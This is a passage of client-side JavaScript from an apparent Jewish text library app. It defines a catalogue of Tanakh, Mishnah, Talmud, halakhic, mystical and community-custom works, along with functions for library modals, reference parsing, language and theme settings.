                            { label: 'Obadiah', labelHe: 'עובדיה', ref: 'Obadiah', chapters: 1 },
                            { label: 'Jonah', labelHe: 'יונה', ref: 'Jonah', chapters: 4 },
                            { label: 'Micah', labelHe: 'מיכה', ref: 'Micah', chapters: 7 },
                            { label: 'Nahum', labelHe: 'נחום', ref: 'Nahum', chapters: 3 },
                            { label: 'Habakkuk', labelHe: 'חבקוק', ref: 'Habakkuk', chapters: 3 },
                            { label: 'Zephaniah', labelHe: 'צפניה', ref: 'Zephaniah', chapters: 3 },
                            { label: 'Haggai', labelHe: 'חגי', ref: 'Haggai', chapters: 2 },
                            { label: 'Zechariah', labelHe: 'זכריה', ref: 'Zechariah', chapters: 14 },
                            { label: 'Malachi', labelHe: 'מלאכי', ref: 'Malachi', chapters: 3 },
                        ]
                    },
                    {
                        title: 'Writings (Ketuvim)', titleHe: 'כתובים',
                        items: [
                            { label: 'Psalms', labelHe: 'תהילים', ref: 'Psalms', chapters: 150 },
                            { label: 'Proverbs', labelHe: 'משלי', ref: 'Proverbs', chapters: 31 },
                            { label: 'Job', labelHe: 'איוב', ref: 'Job', chapters: 42 },
                            { label: 'Song of Songs', labelHe: 'שיר השירים', ref: 'Song of Songs', chapters: 8 },
                            { label: 'Ruth', labelHe: 'רות', ref: 'Ruth', chapters: 4 },
                            { label: 'Lamentations', labelHe: 'איכה', ref: 'Lamentations', chapters: 5 },
                            { label: 'Ecclesiastes', labelHe: 'קהלת', ref: 'Ecclesiastes', chapters: 12 },
                            { label: 'Esther', labelHe: 'אסתר', ref: 'Esther', chapters: 10 },
                            { label: 'Daniel', labelHe: 'דניאל', ref: 'Daniel', chapters: 12 },
                            { label: 'Ezra', labelHe: 'עזרא', ref: 'Ezra', chapters: 10 },
                            { label: 'Nehemiah', labelHe: 'נחמיה', ref: 'Nehemiah', chapters: 13 },
                            { label: 'I Chronicles', labelHe: 'דברי הימים א', ref: 'I Chronicles', chapters: 29 },
                            { label: 'II Chronicles', labelHe: 'דברי הימים ב', ref: 'II Chronicles', chapters: 36 },
                        ]
                    }
                ]
            },
            mishnah: {
                title: 'Mishnah', titleHe: 'משנה',
                sections: [
                    {
                        title: 'Zeraim (Seeds)', titleHe: 'זרעים',
                        items: [
                            { label: 'Berakhot', labelHe: 'ברכות', ref: 'Mishnah Berakhot', chapters: 9 },
                            { label: 'Peah', labelHe: 'פאה', ref: 'Mishnah Peah', chapters: 8 },
                            { label: 'Demai', labelHe: 'דמאי', ref: 'Mishnah Demai', chapters: 7 },
                            { label: 'Kilaim', labelHe: 'כלאים', ref: 'Mishnah Kilaim', chapters: 9 },
                            { label: 'Sheviit', labelHe: 'שביעית', ref: 'Mishnah Sheviit', chapters: 10 },
                            { label: 'Terumot', labelHe: 'תרומות', ref: 'Mishnah Terumot', chapters: 11 },
                            { label: 'Maasrot', labelHe: 'מעשרות', ref: 'Mishnah Maasrot', chapters: 5 },
                            { label: 'Maaser Sheni', labelHe: 'מעשר שני', ref: 'Mishnah Maaser Sheni', chapters: 5 },
                            { label: 'Challah', labelHe: 'חלה', ref: 'Mishnah Challah', chapters: 4 },
                            { label: 'Orlah', labelHe: 'ערלה', ref: 'Mishnah Orlah', chapters: 3 },
                            { label: 'Bikkurim', labelHe: 'ביכורים', ref: 'Mishnah Bikkurim', chapters: 4 },
                        ]
                    },
                    {
                        title: 'Moed (Festivals)', titleHe: 'מועד',
                        items: [
                            { label: 'Shabbat', labelHe: 'שבת', ref: 'Mishnah Shabbat', chapters: 24 },
                            { label: 'Eruvin', labelHe: 'עירובין', ref: 'Mishnah Eruvin', chapters: 10 },
                            { label: 'Pesachim', labelHe: 'פסחים', ref: 'Mishnah Pesachim', chapters: 10 },
                            { label: 'Shekalim', labelHe: 'שקלים', ref: 'Mishnah Shekalim', chapters: 8 },
                            { label: 'Yoma', labelHe: 'יומא', ref: 'Mishnah Yoma', chapters: 8 },
                            { label: 'Sukkah', labelHe: 'סוכה', ref: 'Mishnah Sukkah', chapters: 5 },
                            { label: 'Beitzah', labelHe: 'ביצה', ref: 'Mishnah Beitzah', chapters: 5 },
                            { label: 'Rosh Hashanah', labelHe: 'ראש השנה', ref: 'Mishnah Rosh Hashanah', chapters: 4 },
                            { label: 'Taanit', labelHe: 'תענית', ref: 'Mishnah Taanit', chapters: 4 },
                            { label: 'Megillah', labelHe: 'מגילה', ref: 'Mishnah Megillah', chapters: 4 },
                            { label: 'Moed Katan', labelHe: 'מועד קטן', ref: 'Mishnah Moed Katan', chapters: 3 },
                            { label: 'Chagigah', labelHe: 'חגיגה', ref: 'Mishnah Chagigah', chapters: 3 },
                        ]
                    },
                    {
                        title: 'Nashim (Women)', titleHe: 'נשים',
                        items: [
                            { label: 'Yevamot', labelHe: 'יבמות', ref: 'Mishnah Yevamot', chapters: 16 },
                            { label: 'Ketubot', labelHe: 'כתובות', ref: 'Mishnah Ketubot', chapters: 13 },
                            { label: 'Nedarim', labelHe: 'נדרים', ref: 'Mishnah Nedarim', chapters: 11 },
                            { label: 'Nazir', labelHe: 'נזיר', ref: 'Mishnah Nazir', chapters: 9 },
                            { label: 'Sotah', labelHe: 'סוטה', ref: 'Mishnah Sotah', chapters: 9 },
                            { label: 'Gittin', labelHe: 'גיטין', ref: 'Mishnah Gittin', chapters: 9 },
                            { label: 'Kiddushin', labelHe: 'קידושין', ref: 'Mishnah Kiddushin', chapters: 4 },
                        ]
                    },
                    {
                        title: 'Nezikin (Damages)', titleHe: 'נזיקין',
                        items: [
                            { label: 'Bava Kamma', labelHe: 'בבא קמא', ref: 'Mishnah Bava Kamma', chapters: 10 },
                            { label: 'Bava Metzia', labelHe: 'בבא מציעא', ref: 'Mishnah Bava Metzia', chapters: 10 },
                            { label: 'Bava Batra', labelHe: 'בבא בתרא', ref: 'Mishnah Bava Batra', chapters: 10 },
                            { label: 'Sanhedrin', labelHe: 'סנהדרין', ref: 'Mishnah Sanhedrin', chapters: 11 },
                            { label: 'Makkot', labelHe: 'מכות', ref: 'Mishnah Makkot', chapters: 3 },
                            { label: 'Shevuot', labelHe: 'שבועות', ref: 'Mishnah Shevuot', chapters: 8 },
                            { label: 'Eduyot', labelHe: 'עדויות', ref: 'Mishnah Eduyot', chapters: 8 },
                            { label: 'Avodah Zarah', labelHe: 'עבודה זרה', ref: 'Mishnah Avodah Zarah', chapters: 5 },
                            { label: 'Avot', labelHe: 'אבות', ref: 'Mishnah Avot', chapters: 6 },
                            { label: 'Horayot', labelHe: 'הוריות', ref: 'Mishnah Horayot', chapters: 3 },
                        ]
                    },
                    {
                        title: 'Kodashim (Holy Things)', titleHe: 'קדשים',
                        items: [
                            { label: 'Zevachim', labelHe: 'זבחים', ref: 'Mishnah Zevachim', chapters: 14 },
                            { label: 'Menachot', labelHe: 'מנחות', ref: 'Mishnah Menachot', chapters: 13 },
                            { label: 'Chullin', labelHe: 'חולין', ref: 'Mishnah Chullin', chapters: 12 },
                            { label: 'Bekhorot', labelHe: 'בכורות', ref: 'Mishnah Bekhorot', chapters: 9 },
                            { label: 'Arakhin', labelHe: 'ערכין', ref: 'Mishnah Arakhin', chapters: 9 },
                            { label: 'Temurah', labelHe: 'תמורה', ref: 'Mishnah Temurah', chapters: 7 },
                            { label: 'Keritot', labelHe: 'כריתות', ref: 'Mishnah Keritot', chapters: 6 },
                            { label: 'Meilah', labelHe: 'מעילה', ref: 'Mishnah Meilah', chapters: 6 },
                            { label: 'Tamid', labelHe: 'תמיד', ref: 'Mishnah Tamid', chapters: 7 },
                            { label: 'Middot', labelHe: 'מידות', ref: 'Mishnah Middot', chapters: 5 },
                            { label: 'Kinnim', labelHe: 'קינים', ref: 'Mishnah Kinnim', chapters: 3 },
                        ]
                    },
                    {
                        title: 'Taharot (Purity)', titleHe: 'טהרות',
                        items: [
                            { label: 'Keilim', labelHe: 'כלים', ref: 'Mishnah Keilim', chapters: 30 },
                            { label: 'Oholot', labelHe: 'אהלות', ref: 'Mishnah Oholot', chapters: 18 },
                            { label: 'Negaim', labelHe: 'נגעים', ref: 'Mishnah Negaim', chapters: 14 },
                            { label: 'Parah', labelHe: 'פרה', ref: 'Mishnah Parah', chapters: 12 },
                            { label: 'Taharot', labelHe: 'טהרות', ref: 'Mishnah Taharot', chapters: 10 },
                            { label: 'Mikvaot', labelHe: 'מקוואות', ref: 'Mishnah Mikvaot', chapters: 10 },
                            { label: 'Niddah', labelHe: 'נידה', ref: 'Mishnah Niddah', chapters: 10 },
                            { label: 'Makhshirin', labelHe: 'מכשירים', ref: 'Mishnah Makhshirin', chapters: 6 },
                            { label: 'Zavim', labelHe: 'זבים', ref: 'Mishnah Zavim', chapters: 5 },
                            { label: 'Tevul Yom', labelHe: 'טבול יום', ref: 'Mishnah Tevul Yom', chapters: 4 },
                            { label: 'Yadayim', labelHe: 'ידיים', ref: 'Mishnah Yadayim', chapters: 4 },
                            { label: 'Oktzin', labelHe: 'עוקצין', ref: 'Mishnah Oktzin', chapters: 3 },
                        ]
                    }
                ]
            },
            talmud: {
                title: 'Talmud', titleHe: 'תלמוד',
                sections: [
                    {
                        title: 'Seder Zeraim', titleHe: 'סדר זרעים',
                        items: [
                            { label: 'Berakhot', labelHe: 'ברכות', ref: 'Berakhot 2a', useRefGrid: true },
                        ]
                    },
                    {
                        title: 'Seder Moed', titleHe: 'סדר מועד',
                        items: [
                            { label: 'Shabbat', labelHe: 'שבת', ref: 'Shabbat 2a', useRefGrid: true },
                            { label: 'Eruvin', labelHe: 'עירובין', ref: 'Eruvin 2a', useRefGrid: true },
                            { label: 'Pesachim', labelHe: 'פסחים', ref: 'Pesachim 2a', useRefGrid: true },
                            { label: 'Yoma', labelHe: 'יומא', ref: 'Yoma 2a', useRefGrid: true },
                            { label: 'Sukkah', labelHe: 'סוכה', ref: 'Sukkah 2a', useRefGrid: true },
                            { label: 'Beitzah', labelHe: 'ביצה', ref: 'Beitzah 2a', useRefGrid: true },
                            { label: 'Rosh Hashanah', labelHe: 'ראש השנה', ref: 'Rosh Hashanah 2a', useRefGrid: true },
                            { label: 'Taanit', labelHe: 'תענית', ref: 'Taanit 2a', useRefGrid: true },
                            { label: 'Megillah', labelHe: 'מגילה', ref: 'Megillah 2a', useRefGrid: true },
                            { label: 'Moed Katan', labelHe: 'מועד קטן', ref: 'Moed Katan 2a', useRefGrid: true },
                            { label: 'Chagigah', labelHe: 'חגיגה', ref: 'Chagigah 2a', useRefGrid: true },
                        ]
                    },
                    {
                        title: 'Seder Nashim', titleHe: 'סדר נשים',
                        items: [
                            { label: 'Yevamot', labelHe: 'יבמות', ref: 'Yevamot 2a', useRefGrid: true },
                            { label: 'Ketubot', labelHe: 'כתובות', ref: 'Ketubot 2a', useRefGrid: true },
                            { label: 'Nedarim', labelHe: 'נדרים', ref: 'Nedarim 2a', useRefGrid: true },
                            { label: 'Nazir', labelHe: 'נזיר', ref: 'Nazir 2a', useRefGrid: true },
                            { label: 'Sotah', labelHe: 'סוטה', ref: 'Sotah 2a', useRefGrid: true },
                            { label: 'Gittin', labelHe: 'גיטין', ref: 'Gittin 2a', useRefGrid: true },
                            { label: 'Kiddushin', labelHe: 'קידושין', ref: 'Kiddushin 2a', useRefGrid: true },
                        ]
                    },
                    {
                        title: 'Seder Nezikin', titleHe: 'סדר נזיקין',
                        items: [
                            { label: 'Bava Kamma', labelHe: 'בבא קמא', ref: 'Bava Kamma 2a', useRefGrid: true },
                            { label: 'Bava Metzia', labelHe: 'בבא מציעא', ref: 'Bava Metzia 2a', useRefGrid: true },
                            { label: 'Bava Batra', labelHe: 'בבא בתרא', ref: 'Bava Batra 2a', useRefGrid: true },
                            { label: 'Sanhedrin', labelHe: 'סנהדרין', ref: 'Sanhedrin 2a', useRefGrid: true },
                            { label: 'Makkot', labelHe: 'מכות', ref: 'Makkot 2a', useRefGrid: true },
                            { label: 'Shevuot', labelHe: 'שבועות', ref: 'Shevuot 2a', useRefGrid: true },
                            { label: 'Avodah Zarah', labelHe: 'עבודה זרה', ref: 'Avodah Zarah 2a', useRefGrid: true },
                            { label: 'Horayot', labelHe: 'הוריות', ref: 'Horayot 2a', useRefGrid: true },
                        ]
                    },
                    {
                        title: 'Seder Kodashim', titleHe: 'סדר קדשים',
                        items: [
                            { label: 'Zevachim', labelHe: 'זבחים', ref: 'Zevachim 2a', useRefGrid: true },
                            { label: 'Menachot', labelHe: 'מנחות', ref: 'Menachot 2a', useRefGrid: true },
                            { label: 'Chullin', labelHe: 'חולין', ref: 'Chullin 2a', useRefGrid: true },
                            { label: 'Bekhorot', labelHe: 'בכורות', ref: 'Bekhorot 2a', useRefGrid: true },
                            { label: 'Arakhin', labelHe: 'ערכין', ref: 'Arakhin 2a', useRefGrid: true },
                            { label: 'Temurah', labelHe: 'תמורה', ref: 'Temurah 2a', useRefGrid: true },
                            { label: 'Keritot', labelHe: 'כריתות', ref: 'Keritot 2a', useRefGrid: true },
                            { label: 'Meilah', labelHe: 'מעילה', ref: 'Meilah 2a', useRefGrid: true },
                            { label: 'Tamid', labelHe: 'תמיד', ref: 'Tamid 31a', useRefGrid: true },
                            { label: 'Niddah', labelHe: 'נידה', ref: 'Niddah 2a', useRefGrid: true },
                        ]
                    }
                ]
            },
            halakhah: {
                title: 'Halakhah', titleHe: 'הלכה',
                sections: [
                    {
                        title: 'Shulchan Arukh', titleHe: 'שולחן ערוך',
                        items: [
                            { label: 'Orach Chayim', labelHe: 'אורח חיים', ref: 'Shulchan Arukh, Orach Chayim 1', useRefGrid: true },
                            { label: "Yoreh De'ah", labelHe: 'יורה דעה', ref: "Shulchan Arukh, Yoreh De'ah 1", useRefGrid: true },
                            { label: 'Even HaEzer', labelHe: 'אבן העזר', ref: 'Shulchan Arukh, Even HaEzer 1', useRefGrid: true },
                            { label: 'Choshen Mishpat', labelHe: 'חושן משפט', ref: 'Shulchan Arukh, Choshen Mishpat 1', useRefGrid: true },
                        ]
                    },
                    {
                        title: 'Mishneh Torah (Rambam)', titleHe: 'משנה תורה (רמב"ם)',
                        items: [
                            { label: "Hilkhot De'ot", labelHe: 'הלכות דעות', ref: 'Mishneh Torah, Human Dispositions 1', useRefGrid: true },
                            { label: 'Hilkhot Shabbat', labelHe: 'הלכות שבת', ref: 'Mishneh Torah, Shabbat 1', useRefGrid: true },
                            { label: 'Hilkhot Teshuvah', labelHe: 'הלכות תשובה', ref: 'Mishneh Torah, Repentance 1', useRefGrid: true },
                            { label: 'Hilkhot Tefillah', labelHe: 'הלכות תפילה', ref: 'Mishneh Torah, Prayer and the Priestly Blessing 1', useRefGrid: true },
                            { label: 'Hilkhot Kashrut', labelHe: 'הלכות מאכלות אסורות', ref: 'Mishneh Torah, Forbidden Foods 1', useRefGrid: true },
                        ]
                    },
                    {
                        // Ordered by the reader's community (orderedLibraryItems):
                        // Sephardi and Mizrahi readers see their poskim first.
                        title: 'Later Authorities (Achronim)', titleHe: 'אחרונים',
                        minhagOrder: {
                            sephardi: ['Kaf HaChayim', 'Ben Ish Hai', 'Mishnah Berurah', 'Kitzur Shulchan Arukh', 'Aruch HaShulchan', 'Chayei Adam'],
                            ashkenazi: ['Mishnah Berurah', 'Aruch HaShulchan', 'Kitzur Shulchan Arukh', 'Chayei Adam', 'Kaf HaChayim', 'Ben Ish Hai'],
                        },
                        items: [
                            { label: 'Mishnah Berurah', labelHe: 'משנה ברורה', ref: 'Mishnah Berurah 1', useRefGrid: true },
                            { label: 'Kitzur Shulchan Arukh', labelHe: 'קיצור שולחן ערוך', ref: 'Kitzur Shulchan Arukh 1', useRefGrid: true },
                            { label: 'Aruch HaShulchan', labelHe: 'ערוך השולחן', ref: 'Aruch HaShulchan, Orach Chayim 1', useRefGrid: true },
                            { label: 'Chayei Adam', labelHe: 'חיי אדם', ref: 'Chayei Adam 1', useRefGrid: true },
                            { label: 'Kaf HaChayim', labelHe: 'כף החיים', ref: 'Kaf HaChayim on Shulchan Arukh, Orach Chayim 1', useRefGrid: true },
                            { label: 'Ben Ish Hai', labelHe: 'בן איש חי', ref: 'Ben Ish Hai, Halachot 1st Year, Bereshit 1', useRefGrid: true },
                        ]
                    }
                ]
            },
            kabbalah: {
                title: 'Kabbalah & Thought', titleHe: 'קבלה ומחשבה',
                sections: [
                    {
                        title: 'Ethics & Mussar', titleHe: 'מוסר',
                        items: [
                            { label: 'Pirkei Avot', labelHe: 'פרקי אבות', ref: 'Pirkei Avot', chapters: 6 },
                            { label: 'Mesillat Yesharim', labelHe: 'מסילת ישרים', ref: 'Mesillat Yesharim 1', useRefGrid: true },
                            { label: 'Duties of the Heart', labelHe: 'חובות הלבבות', ref: 'Duties of the Heart, Introduction 1', useRefGrid: true },
                            { label: 'Orchot Tzaddikim', labelHe: 'אורחות צדיקים', ref: 'Orchot Tzaddikim, Introduction 1', useRefGrid: true },
                        ]
                    },
                    {
                        title: 'Mysticism & Kabbalah', titleHe: 'קבלה ומיסטיקה',
                        items: [
                            { label: 'Tanya', labelHe: 'תניא', ref: 'Tanya, Likutei Amarim 1', useRefGrid: true },
                            { label: 'Zohar on Torah', labelHe: 'זוהר על התורה', ref: 'Zohar, Genesis 1a', useRefGrid: true },
                            { label: 'Sefer Yetzirah', labelHe: 'ספר יצירה', ref: 'Sefer Yetzirah 1', useRefGrid: true },
                        ]
                    },
                    {
                        title: 'Philosophy & Theology', titleHe: 'פילוסופיה ותאולוגיה',
                        items: [
                            { label: 'Guide for the Perplexed', labelHe: 'מורה נבוכים', ref: 'Guide for the Perplexed, Part 1 1', useRefGrid: true },
                            { label: 'Kuzari', labelHe: 'הכוזרי', ref: 'Kuzari 1', useRefGrid: true },
                            { label: 'Emunot ve-Deot', labelHe: 'אמונות ודעות', ref: 'Emunot ve-Deot, Introduction 1', useRefGrid: true },
                        ]
                    }
                ]
            },
            customs: {
                title: 'Community Customs', titleHe: 'מנהגים קהילתיים',
                sections: [
                    {
                        title: 'Sephardic Communities', titleHe: 'קהילות ספרדיות',
                        items: [
                            { label: 'Sephardic', labelHe: 'ספרדי', customsFile: 'Sefardic' },
                            { label: 'Moroccan', labelHe: 'מרוקאי', customsFile: 'Moroccan' },
                            { label: 'Iraqi', labelHe: 'עיראקי', customsFile: 'Iraqi' },
                            { label: 'Syrian', labelHe: 'סורי', customsFile: 'Syrian' },
                            { label: 'Turkish-Ottoman', labelHe: 'טורקי-עות׳מאני', customsFile: 'Turkish-Ottoman' },
                            { label: 'Persian', labelHe: 'פרסי', customsFile: 'Persian' },
                            { label: 'Bukharian', labelHe: 'בוכרי', customsFile: 'Bukharian' },
                            { label: 'Greek-Romaniote', labelHe: 'רומניוטי', customsFile: 'Greek-Romaniote' },
                        ]
                    },
                    {
                        title: 'Mizrachi & Eastern Communities', titleHe: 'קהילות מזרחיות',
                        items: [
                            { label: 'Yemenite', labelHe: 'תימני', customsFile: 'Yemenite' },
                            { label: 'Georgian', labelHe: 'גרוזיני', customsFile: 'Georgian' },
                            { label: 'Kavkazi / Mountain Jewish', labelHe: 'קווקזי', customsFile: 'Kavkazi' },
                            { label: 'Ethiopian', labelHe: 'אתיופי', customsFile: 'Ethiopian' },
                        ]
                    },
                    {
                        title: 'Ashkenazic Communities', titleHe: 'קהילות אשכנזיות',
                        items: [
                            { label: 'Ashkenazic', labelHe: 'אשכנזי', customsFile: 'Ashkenaz' },
                            { label: 'Chassidic', labelHe: 'חסידי', query: 'Chassidic customs and minhagim' },
                            { label: 'Litvish / Yeshivish', labelHe: 'ליטאי', query: 'Litvish Lithuanian Jewish customs' },
                        ]
                    }
                ]
            }
        };

        // What a library item does once the category modal has closed.
        function libraryItemAction(item) {
            if (item.chapters && item.chapters > 0) return () => openChapterGrid(item.ref, item.chapters);
            if (item.useRefGrid) return () => { void readText(item.ref); };
            if (item.customsFile) return () => { void displayCommunity(item.customsFile); };
            if (item.query) return () => setQuery(item.query);
            return null;
        }

        function libraryItemTypeLabel(item, _isHe) {
            if (item.chapters && item.chapters > 0) return t('shell.library_chapter_count', { count: item.chapters });
            return t('shell.library_customs');
        }

        function libraryItemButton(item, isHe) {
            const btn = document.createElement('button');
            btn.type = 'button';
            btn.className = 'chapter-grid-item';

            const numberSpan = document.createElement('span');
            numberSpan.className = 'chapter-grid-item-number';
            numberSpan.textContent = isHe ? (item.labelHe || item.label) : ownNameOr(item.label);
            btn.appendChild(numberSpan);
            if (!item.useRefGrid) {
                const typeSpan = document.createElement('span');
                typeSpan.className = 'chapter-grid-item-label';
                typeSpan.textContent = libraryItemTypeLabel(item, isHe);
                btn.appendChild(typeSpan);
            }

            const action = libraryItemAction(item);
            if (action) {
                btn.onclick = () => {
                    closeLibraryCategory();
                    action();
                };
            }
            return btn;
        }

        // A section's items in the order its `minhagOrder` gives the reader's
        // community (Mizrahi readers share the Sephardi order); anything the
        // order doesn't name keeps its place after the named ones.
        function orderedLibraryItems(sec) {
            if (!sec.minhagOrder) return sec.items;
            const minhag = window.ShelahState?.getMinhag?.() || 'sephardi';
            const order = sec.minhagOrder[minhag === 'ashkenazi' ? 'ashkenazi' : 'sephardi'] || [];
            const rank = (item) => {
                const index = order.indexOf(item.label);
                return index === -1 ? order.length : index;
            };
            return sec.items.map((item, index) => ({ item, index }))
                .sort((a, b) => (rank(a.item) - rank(b.item)) || (a.index - b.index))
                .map(({ item }) => item);
        }

        // The category on screen, so a language switch (or its names
        // arriving) can relabel the open window in place.
        let openLibraryCategoryKey = null;

        function openLibraryCategory(key, { relabel = false } = {}) {
            const cat = HOME_LIBRARY_CATEGORIES[key];
            if (!cat) return;
            openLibraryCategoryKey = key;
            const modal = document.getElementById('libraryCategoryModal');
            const titleEl = document.getElementById('libraryCategoryTitle');
            const subtitleEl = document.getElementById('libraryCategorySubtitle');
            const bodyEl = document.getElementById('libraryCategoryBody');
            if (!modal || !titleEl || !bodyEl) return;

            const isHe = isHebrewMode();
            titleEl.textContent = isHe ? cat.titleHe : ownNameOr(cat.title);
            if (subtitleEl) subtitleEl.textContent = t('shell.select_text_to_read');

            bodyEl.innerHTML = '';
            cat.sections.forEach(sec => {
                const secDiv = document.createElement('div');
                secDiv.className = 'chapter-grid-section-block';

                const secTitle = document.createElement('p');
                secTitle.className = 'chapter-grid-group-label mb-2';
                secTitle.textContent = isHe ? (sec.titleHe || sec.title) : ownNameOr(sec.title);
                secDiv.appendChild(secTitle);

                const grid = document.createElement('div');
                grid.className = 'chapter-grid-section-items';

                orderedLibraryItems(sec).forEach(item => grid.appendChild(libraryItemButton(item, isHe)));

                secDiv.appendChild(grid);
                bodyEl.appendChild(secDiv);
            });

            if (relabel) return;
            modal.classList.add('flex');
            presentEl(modal, pickerMotion(modal));
        }

        function closeLibraryCategory() {
            const modal = document.getElementById('libraryCategoryModal');
            if (!modal) return;
            openLibraryCategoryKey = null;
            dismissEl(modal, { ...pickerMotion(modal), onHidden: () => modal.classList.remove('flex') });
        }

        // A language switch, or its names arriving: relabel an open library
        // category in the language now on screen, without replaying its entrance.
        function relabelOpenLibraryCategory() {
            if (openLibraryCategoryKey) openLibraryCategory(openLibraryCategoryKey, { relabel: true });
        }

        function normalizeChapterGridBookName(bookName) {
            const raw = String(bookName || '').replace(/\s+/g, ' ').trim();
            if (!raw) return '';

            const aliasMap = {
                '1 Samuel': 'I Samuel',
                '2 Samuel': 'II Samuel',
                '1 Kings': 'I Kings',
                '2 Kings': 'II Kings',
                '1 Chronicles': 'I Chronicles',
                '2 Chronicles': 'II Chronicles',
            };

            return aliasMap[raw] || raw;
        }

        function parseBookAndChapter(ref) {
            const raw = String(ref || '').replace(/\s+/g, ' ').trim();
            if (!raw) return null;

            const normalizedBookOnly = normalizeChapterGridBookName(raw);
            if (CHAPTER_GRID_BOOKS[normalizedBookOnly]) {
                return { book: normalizedBookOnly, chapter: 1 };
            }

            const withChapterMatch = CHAPTER_REF_RE.exec(raw);
            if (!withChapterMatch) return null;

            return {
                book: normalizeChapterGridBookName(String(withChapterMatch[1] || '').trim()),
                chapter: Number(withChapterMatch[2] || 0),
            };
        }

        function shouldOpenChapterGrid(ref) {
            const parsed = parseBookAndChapter(ref);
            if (parsed?.chapter !== 1) return null;
            const count = CHAPTER_GRID_BOOKS[parsed.book];
            if (!count || count <= 1) return null;
            return { book: parsed.book, chapters: count };
        }

        function parseIndexAndSection(ref) {
            const raw = String(ref || '').replace(/\s+/g, ' ').trim();
            if (!raw) return null;

            const chapterCandidate = raw.split(':')[0].trim();
            const match = INDEX_SECTION_RE.exec(chapterCandidate);
            if (!match) return null;

            const indexTitle = closeUpCommas(String(match[1] || '')).trim();
            const sectionToken = String(match[2] || '').trim().toLowerCase();
            if (!indexTitle || !sectionToken) return null;

            return {
                indexTitle,
                sectionToken,
            };
        }

        function shouldOpenReferenceGrid(ref) {
            const parsed = parseIndexAndSection(ref);
            if (!parsed) return null;

            // Open broad section selector when users start from a first-section ref.
            if (!/^(1|1a|2a)$/i.test(parsed.sectionToken)) {
                return null;
            }

            const tanakhBookName = normalizeChapterGridBookName(parsed.indexTitle);
            if (CHAPTER_GRID_BOOKS[tanakhBookName]) {
                return null;
            }

            return parsed.indexTitle;
        }

        function detectRegionalDefaults() {
            const timezone = String(Intl.DateTimeFormat().resolvedOptions().timeZone || '');
            if (/asia\/jerusalem/i.test(timezone)) {
                return { language: 'he', readerLayout: 'hebrew' };
            }
            return { language: 'en', readerLayout: 'bilingual' };
        }

        const regionalDefaults = detectRegionalDefaults();

        const appState = {
            suggestionItems: [],
            activeSuggestionIndex: -1,
            // The verse group under the references: 'loading' shows its
            // skeleton; `close` when nothing matched exactly (verse_search.py).
            verseSearch: { state: 'idle', close: false, items: [] },
            // The page on screen under any overlay (see routeViewOnScreen):
            // { type, value, view } with `view` the currentView it goes with.
            // null while a page is loading in its place.
            shownView: { type: 'home', value: null, view: null },
            prefs: {
                mode: 'balanced',
                community: 'All',
                webSearch: true,
                readerLayout: regionalDefaults.readerLayout,
                fontSize: 18,
                lineHeight: 1.8,
                showLeftSidebar: true,
                showRightSidebar: false,
                metadataFilters: {
                    era: '',
                    author: '',
                    category: '',
                    geography: '',
                    nusach: '',
                },
                transliteration: false,
                showVowels: true,
                showCantillation: true,
                shulMode: false,
                shulAutoScroll: false,
                shulScrollSpeed: 28,
                theme: 'system',
            },
            // Session-only "peek" state for the Shul-mode library sidebar -- NOT
            // persisted. Always starts collapsed whenever Shul mode is
            // (re-)enabled; see applyShulMode()/toggleShulLibrarySidebar().
            shulSidebarOpen: false,
            currentView: null,
            readingState: {},
            reliability: {
                lastHeartbeat: null,
                stats: null,
            },
        };
        window.appState = appState;
        const selectionCommentaryState = {
            groupedCommentaries: [],
            wordInfo: null,
            selectedText: '',
            activeCommentaryRef: '',
            // 'selection': the panel answers the passage the reader highlighted.
            // 'reading': the reader opened it without selecting anything, so it
            // lists the commentary on the verse they are on and follows them
            // as they read (see startReadingCommentary).
            mode: 'selection',
            readingRef: '',
            // The verse the panel is about (the header, the prev/next steps) and
            // whether the reader chose it -- pressed it or stepped to it -- so
            // reading on must not move the panel away from it.
            pasukRef: '',
            pinned: false,
        };
        let commentaryAvailableForCurrentSelection = false;
        let syncedPrefsUserId = null;
        // Whether the last refreshAuthUi() saw a signed-in user (null: not yet run).
        let lastAuthSignedIn = null;
        let shulScrollFrame = null;
        let inspectorPollInterval = null;
        // Tracks the previous applyShulMode() enabled state so it can reset the
        // sidebar "peek" below exactly on the false→true transition, not on every
        // call (e.g. the window-resize handler re-calls applyShulMode() on every
        // resize while Shul mode stays on, which must NOT re-collapse a sidebar
        // the user just peeked open).
        let shulModeWasEnabled = false;

        // The language on screen: any switched-on code (siteLanguage,
        // topbar_shared.js, reads locales/meta.json through the page catalog).
        function getCurrentLanguage() {
            return siteLanguage(displayedLanguage || document.documentElement.getAttribute('lang'));
        }

        function savedLanguage() {
            return siteLanguage(localStorage.getItem('preferredLanguage'));
        }

        // Hebrew specifically (Hebrew source text, the Hebrew calendar and
        // keyboard), not "a right-to-left language" (that is the registry's
        // direction) and not "not English".
        function isHebrewMode() {
            return getCurrentLanguage() === 'he';
        }

        // A right-to-left interface language (he, ar): direction and alignment
        // of boxes, as opposed to isHebrewMode()'s Hebrew-specific content.
        function isRtlMode() {
            return window.ShelahI18n.direction(getCurrentLanguage()) === 'rtl';
        }

        function containsHebrewLetters(text = '') {
            return /[\u05D0-\u05EA]/.test(String(text || ''));
        }

        // Interface text by key (locales/<code>/shell.json and the other client
        // namespaces), in the language on screen. static/js/i18n.js does the
        // lookup; { count } picks the plural form.
        function t(key, values) {
            return window.ShelahI18n.translate(getCurrentLanguage(), key, values);
        }

        // What to tell the reader about a failed request: the text its error
        // names (userMessageKey), else a general one. An error's own message is
        // English and for the log, never for the screen.
        function errorTail(error) {
            return t(error?.userMessageKey || 'conversation.something_went_wrong_please_try_again');
        }

        const THEME_PREFERENCE_OPTIONS = ['light', 'dark', 'system'];

        // Older saves (and the account copy) may hold other spellings for "follow
        // the device"; they read as System and are rewritten at boot.
        const LEGACY_SYSTEM_THEME_VALUES = ['auto', 'os', 'default', 'device'];

        function normalizeThemePreference(value) {
            const normalized = String(value || '').trim().toLowerCase();
            if (LEGACY_SYSTEM_THEME_VALUES.includes(normalized)) {
                return 'system';
            }
            if (THEME_PREFERENCE_OPTIONS.includes(normalized)) {
                return normalized;
            }
            return 'system';
        }

        function getSystemThemePreference() {
            if (window.matchMedia?.('(prefers-color-scheme: dark)').matches) {
                return 'dark';
            }
            return 'light';
        }

        function getResolvedThemePreference(themePreference = appState?.prefs?.theme) {
            const normalized = normalizeThemePreference(themePreference);
            if (normalized === 'system') {
                return getSystemThemePreference();
            }
            return normalized;
        }

        function applyThemePreferenceClass() {
            const resolvedTheme = getResolvedThemePreference();
            const darkMode = resolvedTheme === 'dark';
            // Transitions off for the flip (style.css .theme-switching): forcing
